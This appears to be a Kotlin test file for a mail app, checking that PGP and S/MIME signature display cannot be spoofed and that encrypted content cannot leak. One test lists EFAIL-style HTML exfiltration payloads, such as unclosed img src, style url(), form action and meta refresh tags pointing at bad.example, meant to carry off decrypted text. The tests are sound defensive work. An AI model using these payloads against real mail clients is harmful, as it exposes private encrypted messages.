package com.vknxworks.mailctrl.mail

import com.vknxworks.mailctrl.data.pgp.MessageChecker
import com.vknxworks.mailctrl.data.pgp.PgpView
import com.vknxworks.mailctrl.data.pgp.StoredKey
import com.vknxworks.mailctrl.data.smime.SmimeSigView
import com.vknxworks.mailctrl.pgp.CertLookup
import com.vknxworks.mailctrl.pgp.KeyType
import com.vknxworks.mailctrl.pgp.PgpEngine
import com.vknxworks.mailctrl.smime.Pkcs12
import com.vknxworks.mailctrl.smime.SmimeEngine
import com.vknxworks.mailctrl.smime.SmimeEngineTest
import kotlinx.coroutines.runBlocking
import org.bouncycastle.asn1.DEROctetString
import org.bouncycastle.asn1.cms.CMSObjectIdentifiers
import org.bouncycastle.asn1.cms.ContentInfo
import org.bouncycastle.asn1.cms.SignedData
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test
import java.util.Base64

/**
 * Only exactly what a signature covers may stand under "Signed by": real signatures by made-up people, with all sorts
 * of things put around them. The same cases as in MailCtrl for Linux (signed_view_tests.rs).
 */
class SignedViewTest {
    private companion object {
        const val EVIL = "PAY 500 TO MALLORY"
        const val REAL = "The real words of Bob."
        val bob by lazy { PgpEngine.generate("Bob", "bob@example.org", CharArray(0), KeyType.CURVE25519) }
        val alice by lazy { PgpEngine.generate("Alice", "alice@example.org", CharArray(0), KeyType.CURVE25519) }
        val smimeSigner by lazy { Pkcs12.read(Base64.getDecoder().decode(SmimeEngineTest.P12), "s3cret".toCharArray()) }
    }

    private class Case(
        val name: String,
        val mail: String,
        /** It has a part that is signed; else the message must count as not signed at all. */
        val signed: Boolean,
        /** There is more, and it can only be seen as not signed. */
        val more: Boolean,
        /** The signature itself doesn't stay out of sight in the whole message. */
        val leftover: Boolean = false,
    )

    private fun part(type: String, text: String) = "Content-Type: $type\r\n\r\n$text"

    private fun multi(sub: String, b: String, vararg parts: String) =
        "Content-Type: multipart/$sub; boundary=\"$b\"\r\n\r\n" + parts.joinToString("") { "--$b\r\n$it\r\n" } + "--$b--\r\n"

    private fun crlf(b: ByteArray) = String(b).trimEnd().replace("\r\n", "\n").replace("\n", "\r\n")

    private fun sig(data: String) = crlf(PgpEngine.signDetached(data.toByteArray(), PgpEngine.unlock(bob, CharArray(0))))

    private fun signed(content: String, vararg more: String) =
        multi("signed; micalg=pgp-sha256; protocol=\"application/pgp-signature\"", "sig-1", content, part("application/pgp-signature; name=signature.asc", sig(content)), *more)

    private fun smimeSigned(content: String, vararg more: String): String {
        val der = Base64.getMimeEncoder().encodeToString(SmimeEngine.sign(content.toByteArray(), smimeSigner))
        return multi("signed; micalg=sha-256; protocol=\"application/pkcs7-signature\"", "sig-2", content, "Content-Type: application/pkcs7-signature; name=smime.p7s\r\nContent-Transfer-Encoding: base64\r\n\r\n$der", *more)
    }

    private fun clear(text: String) = "-----BEGIN PGP SIGNED MESSAGE-----\r\nHash: SHA256\r\n\r\n$text\r\n${sig(text)}"

    private fun encrypted(inner: String, sign: Boolean): String {
        val data = PgpEngine.encrypt(inner.toByteArray(), listOf(PgpEngine.encryptionKey(alice)!!), if (sign) PgpEngine.unlock(bob, CharArray(0)) else null)
        return multi("encrypted; protocol=\"application/pgp-encrypted\"", "enc-1", part("application/pgp-encrypted", "Version: 1"), part("application/octet-stream; name=encrypted.asc", crlf(data)))
    }

    private fun cases(): List<Case> {
        val real = part("text/plain; charset=utf-8", REAL)
        val evil = part("text/plain; charset=utf-8", EVIL)
        val evilHtml = part("text/html; charset=utf-8", "<p>$EVIL</p>")
        val evilFile = "Content-Type: text/plain; name=\"$EVIL.txt\"\r\nContent-Disposition: attachment; filename=\"$EVIL.txt\"\r\n\r\n$EVIL"
        fun mixed(vararg p: String) = multi("mixed", "mix-1", *p)
        val both = multi("alternative", "alt-2", real, part("text/html; charset=utf-8", "<p>$REAL</p>")).trimEnd()
        return listOf(
            Case("signed, nothing else", signed(real), true, false),
            Case("a third part", signed(real, evil), true, true),
            Case("a third part, HTML", signed(real, evilHtml), true, true),
            Case("a file as third part", signed(real, evilFile), true, true),
            Case("text in the signature's part", multi("signed; protocol=\"application/pgp-signature\"", "sig-1", real, part("text/plain", "$EVIL\r\n${sig(real)}")), true, true, leftover = true),
            Case("text before and after a signed part", mixed(evil, signed(real), evil), true, true),
            Case("HTML before a signed part", mixed(evilHtml, signed(real)), true, true),
            Case("inline signed, nothing else", part("text/plain; charset=utf-8", clear(REAL)), true, false),
            Case("text around an inline block", part("text/plain; charset=utf-8", "$EVIL\r\n${clear(REAL)}\r\n$EVIL"), true, true),
            Case("HTML next to an inline block", multi("alternative", "alt-1", part("text/plain", clear(REAL)), evilHtml), true, true),
            Case("another text part after an inline block", mixed(part("text/plain", clear(REAL)), evil), true, true),
            Case("a file next to an inline block", mixed(part("text/plain", clear(REAL)), evilFile), true, true),
            Case("signed and encrypted", encrypted(real, true), true, false),
            Case("signed, then encrypted", encrypted(signed(real), false), true, false),
            Case("more in the encrypted message than was signed", encrypted(mixed(evil, signed(real)), false), true, true),
            Case("text around an encrypted and signed part", mixed(evil, encrypted(real, true)), true, true),
            Case("S/MIME signed, nothing else", smimeSigned(real), true, false),
            Case("text around an S/MIME signed part", mixed(evil, smimeSigned(real), evil), true, true),
            Case("a third part, S/MIME", smimeSigned(real, evil), true, true),
            Case("a signed message forwarded as a file", mixed(evil, "Content-Type: message/rfc822\r\n\r\nFrom: Bob <bob@example.org>\r\nTo: carol@example.org\r\nSubject: the first one\r\nMIME-Version: 1.0\r\n${signed(real)}"), false, false),
            Case("an inline block quoted in an answer", part("text/plain", "$EVIL\r\n" + clear(REAL).lines().joinToString("\r\n") { "> $it" }), false, false),
            Case("the signed part's line in the middle of a line", "Content-Type: multipart/signed; protocol=\"application/pgp-signature\"; boundary=\"sig-1\"\r\n\r\nx --sig-1\r\n$evil\r\n--sig-1\r\n$real\r\n--sig-1\r\n${part("application/pgp-signature", sig(real))}\r\n--sig-1--\r\n", true, false),
            Case("signed text with an HTML version of its own", signed(both), true, false),
            Case("the signed part's boundary used earlier too", mixed("Content-Type: text/calendar\r\n\r\n${signed(real)}", signed(real).replace(REAL, EVIL)), false, false),
        )
    }

    private val reader = MessageReader { "" }

    /** An S/MIME signature with the message [content] inside it. */
    private fun opaque(content: String): ByteArray {
        val sd = SignedData.getInstance(ContentInfo.getInstance(SmimeEngine.sign(content.toByteArray(), smimeSigner)).content)
        val with = SignedData(sd.digestAlgorithms, ContentInfo(CMSObjectIdentifiers.data, DEROctetString(content.toByteArray())), sd.certificates, sd.crLs, sd.signerInfos)
        return ContentInfo(CMSObjectIdentifiers.signedData, with).getEncoded("DER")
    }

    /** With a signature that isn't good there's nothing to keep apart: all of it is shown, as not signed. */
    @Test
    fun nothingIsHiddenNextToABadSignature() {
        val der = opaque(part("text/plain", REAL)).let { String(it, Charsets.ISO_8859_1).replace("The real words", "The fake words").toByteArray(Charsets.ISO_8859_1) }
        val p7m = "Content-Type: application/pkcs7-mime; smime-type=signed-data; name=smime.p7m\r\nContent-Transfer-Encoding: base64\r\n\r\n${Base64.getMimeEncoder().encodeToString(der)}"
        val raw = "From: Bob <bob@example.org>\r\nMIME-Version: 1.0\r\n" + multi("mixed", "mix-1", p7m, part("text/plain", EVIL))
        val v = runBlocking { checker(listOf(bob)).read(reader.bodyFromRaw("a", "INBOX", 1, raw.toByteArray(), null, null)) }
        assertTrue("${v.smimeSignature?.status} ${everything(v.body)}", !v.signed && v.partSigned && v.whole == null && EVIL in everything(v.body) && "fake words" in everything(v.body))
    }

    /** Everything around an encrypted part is left out of sight and said, whatever it is and whatever can be opened. */
    @Test
    fun whatStandsAroundAnEncryptedPartIsSaid() {
        val real = part("text/plain; charset=utf-8", REAL)
        val evil = part("text/plain; charset=utf-8", EVIL)
        val file = "Content-Type: application/pdf; name=\"$EVIL.pdf\"\r\nContent-Disposition: attachment; filename=\"$EVIL.pdf\"\r\n\r\n%PDF"
        val picture = "Content-Type: image/png; name=\"$EVIL.png\"\r\nContent-ID: <one>\r\nContent-Disposition: inline\r\nContent-Transfer-Encoding: base64\r\n\r\nAAAA"
        fun mixed(vararg p: String) = multi("mixed", "mix-1", *p)
        val block = crlf(PgpEngine.encrypt(REAL.toByteArray(), listOf(PgpEngine.encryptionKey(alice)!!), null))
        val blockSigned = crlf(PgpEngine.encrypt(REAL.toByteArray(), listOf(PgpEngine.encryptionKey(alice)!!), PgpEngine.unlock(bob, CharArray(0))))
        fun p7m(der: ByteArray, type: String) = "Content-Type: application/pkcs7-mime; smime-type=$type; name=smime.p7m\r\nContent-Transfer-Encoding: base64\r\n\r\n${Base64.getMimeEncoder().encodeToString(der)}"
        val smime = p7m(SmimeEngine.encrypt(real.toByteArray(), listOf(smimeSigner.cert)), "enveloped-data")
        val opaque = p7m(opaque(real), "signed-data")
        val broken = p7m(byteArrayOf(1, 2, 3), "enveloped-data")
        val inline = part("text/plain", block)
        val cases = listOf(
            Triple("inline, alone", inline, false),
            Triple("inline, text around it", part("text/plain", "$EVIL\r\n$block\r\n$EVIL"), true),
            Triple("inline that is broken, text around it", part("text/plain", "$EVIL\r\n${block.replace(Regex("(?<=\r\n\r\n)[\\s\\S]{40}"), "A".repeat(40))}"), true),
            Triple("inline and signed, text around it", part("text/plain", "$EVIL\r\n$blockSigned"), true),
            Triple("inline, its own HTML version", multi("alternative", "a-1", inline, part("text/html", "<pre>${block.replace("\r\n", "<br>\r\n")}</pre>")), false),
            Triple("inline, another HTML version", multi("alternative", "a-1", inline, part("text/html", "<p>$EVIL</p>")), true),
            Triple("inline, a file", mixed(inline, file), true),
            Triple("MIME, alone", encrypted(real, false), false),
            Triple("MIME, text", mixed(evil, encrypted(real, false)), true),
            Triple("MIME, a file", mixed(encrypted(real, false), file), true),
            Triple("MIME, a picture", mixed(encrypted(real, false), picture), true),
            Triple("S/MIME, alone", smime, false),
            Triple("S/MIME, a file", mixed(smime, file), true),
            Triple("S/MIME, text", mixed(smime, evil), true),
            Triple("S/MIME that is broken, a file", mixed(broken, file), true),
            Triple("S/MIME signed inside, alone", opaque, false),
            Triple("S/MIME signed inside, a file", mixed(opaque, file), true),
            Triple("S/MIME signed inside, text", mixed(opaque, evil), true),
            Triple("S/MIME, signed inside with a file next to it", p7m(SmimeEngine.encrypt(mixed(opaque, file).toByteArray(), listOf(smimeSigner.cert)), "enveloped-data"), true),
            Triple("PGP, an S/MIME signature in it", encrypted(mixed(real, opaque), false), false),
        )
        val bad = mutableListOf<String>()
        for (state in listOf("open", "locked", "no key")) for ((name, mail, more) in cases) {
            val raw = "From: Bob <bob@example.org>\r\nTo: Alice <alice@example.org>\r\nMIME-Version: 1.0\r\n$mail"
            val v = runBlocking { checker(listOf(alice, bob), state).read(reader.bodyFromRaw("a", "INBOX", 1, raw.toByteArray(), null, null)) }
            val open = v.error == null && v.locked == null
            if (state == "open" && open == "broken" in name) bad += "$state, $name: ${v.error}"
            val shown = everything(v.body)
            val rest = v.whole?.let(::everything)
            if (EVIL in shown) bad += "$state, $name: shown as part of it: $shown"
            if (open && REAL !in shown) bad += "$state, $name: not shown: $shown"
            if (more != (rest != null) || rest != null && (EVIL !in rest || open && REAL !in rest)) bad += "$state, $name: everything: $rest"
            if (v.partEncrypted != (more && v.encrypted && !name.startsWith("S/MIME, signed inside with"))) bad += "$state, $name: not said to be encrypted in part"
            if (v.whole?.attachments.orEmpty().any { it.name.startsWith("smime") || it.name.startsWith("encrypted") }) bad += "$state, $name: the encrypted part as a file"
        }
        assertTrue("${bad.size} problems:\n" + bad.joinToString("\n"), bad.isEmpty())
    }

    private fun checker(rings: List<org.bouncycastle.openpgp.PGPSecretKeyRing>, state: String = "open") = MessageChecker(
        lookup = CertLookup { id -> rings.map(PgpEngine::publicOf).firstOrNull { it.getPublicKey(id) != null } },
        secretKeys = { if (state == "no key") emptyList() else listOf(StoredKey(PgpEngine.info(alice), alice)) },
        unlockedKey = { if (state == "locked") null else PgpEngine.unlock(alice, CharArray(0)) },
        decryptedBody = reader::decryptedBody,
        smimeVerify = { content, s -> SmimeEngine.verify(content, s).let { v -> SmimeSigView(v.status, null, false, null) to v.content } },
        smimeDecrypt = { SmimeEngine.decrypt(it, listOf(smimeSigner)) },
        say = { it.toString() },
    )

    /** A picture stays off the list of files only when the text shows it. */
    @Test
    fun aPictureNoTextShowsIsListed() {
        fun picture(id: String) = "Content-Type: image/png; name=\"$id.png\"\r\nContent-ID: <$id>\r\nContent-Disposition: inline\r\nContent-Transfer-Encoding: base64\r\n\r\nAAAA"
        fun files(text: String) = reader.bodyFromRaw("a", "INBOX", 1, ("MIME-Version: 1.0\r\n" + multi("related", "r-1", text, picture("one@x"), picture("two@x"))).toByteArray(), null, null).files().map { it.name }
        assertEquals(listOf("two@x.png"), files(part("text/html", "<p>Look: <img src=\"cid:one%40x\"></p>")))
        assertEquals(emptyList<String>(), files(part("text/html", "<img src='cid:one@x'><img src=CID:two@x>")))
        assertEquals(listOf("one@x.png", "two@x.png"), files(part("text/plain", "Two pictures")))
    }

    /**
     * What anyone on the way can put around an encrypted part, to carry off its text ("EFAIL", direct exfiltration):
     * something left open that swallows what comes next, or a style that hides it. The same list as on Linux.
     */
    @Test
    fun whatWasEncryptedCannotBeCarriedOff() {
        val openEnds = listOf(
            "<img src=\"https://bad.example/?",
            "<img src='https://bad.example/?",
            "<img src=https://bad.example/?",
            "<a href=\"https://bad.example/?",
            "<a href=\"https://bad.example/?q=1\">",
            "<base href=\"https://bad.example/\">",
            "<style>* { display: none; color: #fff } body { background: url(https://bad.example/?",
            "<style>@import 'https://bad.example/?",
            "<link rel=stylesheet href=\"https://bad.example/?",
            "<form action=https://bad.example/><textarea name=q>",
            "<form action=https://bad.example/><input type=submit><select name=q><option>",
            "<svg><image href=\"https://bad.example/?",
            "<svg><foreignObject><img src=\"https://bad.example/?",
            "<meta http-equiv=refresh content=\"0;url=https://bad.example/?",
            "<div style=\"background: url(https://bad.example/?",
            "<table background=\"https://bad.example/?",
            "<img srcset=\"https://bad.example/?",
            "<video poster=\"https://bad.example/?",
            "<iframe srcdoc=\"<img src='https://bad.example/?",
            "<!-- ",
            "<title>",
            "<noscript><plaintext>",
            "<div style='display:none;font-size:0'>",
            "<body bgcolor=white text=white><font color=white>",
        )
        val secret = "SECRETWORD"
        // The secret text has quotes of its own, that close what was left open.
        val innerHtml = part("text/html; charset=utf-8", "<p>$secret \"quoted\" and 'quoted' </p><img src=\"https://news.example/pic.png\">")
        val innerText = part("text/plain; charset=utf-8", "$secret \"quoted\" and 'quoted' > end")
        fun mixed(vararg p: String) = multi("mixed", "mix-1", *p)
        val block = crlf(PgpEngine.encrypt("$secret \"q\" 'q' >".toByteArray(), listOf(PgpEngine.encryptionKey(alice)!!), null))
        fun p7m(inner: String) = "Content-Type: application/pkcs7-mime; smime-type=enveloped-data; name=smime.p7m\r\nContent-Transfer-Encoding: base64\r\n\r\n" +
            Base64.getMimeEncoder().encodeToString(SmimeEngine.encrypt(inner.toByteArray(), listOf(smimeSigner.cert)))
        val bad = mutableListOf<String>()
        for (openEnd in openEnds) {
            val evil = part("text/html; charset=utf-8", openEnd)
            val close = part("text/html; charset=utf-8", "\"'></a></form></svg></textarea></style>--><p>bye</p>")
            for ((name, mail) in listOf(
                "HTML" to mixed(evil, encrypted(innerHtml, false), close),
                "HTML, signed" to mixed(evil, encrypted(innerHtml, true), close),
                "text" to mixed(evil, encrypted(innerText, false), close),
                "inline" to mixed(part("text/plain", block), evil, close),
                // (S/MIME counts as the message only when it is the first part. What stands outside is still put first.)
                "S/MIME" to mixed(p7m(innerHtml), evil, close),
                "S/MIME, signed" to mixed(p7m(smimeSigned(innerHtml)), evil, close),
            )) {
                val raw = "From: Bob <bob@example.org>\r\nTo: Alice <alice@example.org>\r\nMIME-Version: 1.0\r\n$mail"
                val v = runBlocking { checker(listOf(alice, bob)).read(reader.bodyFromRaw("a", "INBOX", 1, raw.toByteArray(), null, null)) }
                fun no(what: String) { bad += "$openEnd / $name: $what" }
                val w = v.whole
                val apart = w?.apart
                if (w == null || apart == null || v.error != null) {
                    no("nothing says that there is more: ${v.error}")
                    continue
                }
                // Never anything from the internet: not by itself, not for a sender you allowed, not by a tap.
                for (auto in listOf(false, true)) for (tapped in listOf(false, true)) if (w.remoteAllowed(auto, tapped)) no("pictures may load")
                // The encrypted part by itself: only by a tap. With S/MIME only when a good signature shows it wasn't changed.
                if (v.body.remoteAllowed(auto = true, tapped = false)) no("the encrypted part's pictures load by themselves")
                if (v.body.remoteAllowed(auto = false, tapped = true) != (name != "S/MIME")) no("the encrypted part's pictures")
                if ("bad.example" in everything(v.body)) no("shown as part of it")
                // No page has both, and what was encrypted is there as if it stood alone.
                if (w.html.any { secret in it && (openEnd in it || "bye" in it) }) no("in one page")
                if (secret in "${apart.first}" || "bad.example" in "${apart.second}") no("under the wrong title")
                val alone = v.body.html.ifEmpty { listOf(MessageReader.textPage(v.body.text!!)) }
                if (alone.none { secret in it } || !w.html.containsAll(alone)) no("the encrypted part is hidden or drawn differently")
            }
        }
        assertTrue("${bad.size} problems:\n" + bad.joinToString("\n"), bad.isEmpty())
    }

    /** Ordinary mail: as you chose, for all mail or for this sender, or by a tap. */
    @Test
    fun picturesOfOrdinaryMail() {
        val b = reader.bodyFromRaw("a", "INBOX", 1, ("MIME-Version: 1.0\r\n" + part("text/html", "<img src=\"https://news.example/a.png\">")).toByteArray(), null, null)
        assertTrue(b.hasRemoteContent && b.remoteAllowed(true, false) && b.remoteAllowed(false, true) && !b.remoteAllowed(false, false))
    }

    private fun everything(b: MessageBody) = "${b.text} ${b.html} ${b.files().joinToString { it.name }}"

    private fun problems(known: Boolean): List<String> = buildList {
        val rings = if (known) listOf(bob, alice) else listOf(alice)
        val checker = checker(rings)
        for (c in cases()) {
            val raw = "From: Bob <bob@example.org>\r\nTo: Alice <alice@example.org>\r\nSubject: ${c.name}\r\nMIME-Version: 1.0\r\n${c.mail}"
            val v: PgpView = runBlocking { checker.read(reader.bodyFromRaw("a", "INBOX", 1, raw.toByteArray(), null, null)) }
            val shown = everything(v.body)
            if (v.error != null || v.locked != null) add("${c.name}: ${v.error}")
            if (v.signed && EVIL in shown) add("${c.name}: under a signature: $shown")
            if (!known && "S/MIME" !in c.name) {
                if (v.signed) add("${c.name}: signed by an unknown key")
                // Text around an encrypted part: left out, and that is said.
                if (c.name.startsWith("text around an encrypted") && v.whole == null) add("${c.name}: nothing says that there is more")
                if (c.more != v.partSigned && !c.name.startsWith("text around an encrypted")) add("${c.name}: said to be signed in part: ${v.partSigned}")
                continue
            }
            if (c.signed != v.signed) add("${c.name}: signed ${v.signed}, ${v.signature?.status}")
            if (c.signed && REAL !in shown) add("${c.name}: the signed text isn't there: $shown")
            val rest = v.whole?.let(::everything)
            if (c.more != (rest != null) || rest != null && (EVIL !in rest || REAL !in rest || "BEGIN PGP" in rest && !c.leftover)) add("${c.name}: the whole message: $rest")
        }
    }

    @Test
    fun onlyWhatIsSignedStandsUnderSignedBy() {
        val bad = problems(known = true)
        assertTrue("${bad.size} problems:\n" + bad.joinToString("\n"), bad.isEmpty())
    }

    @Test
    fun nothingIsSignedByAnUnknownKey() {
        val bad = problems(known = false)
        assertTrue("${bad.size} problems:\n" + bad.joinToString("\n"), bad.isEmpty())
    }
}
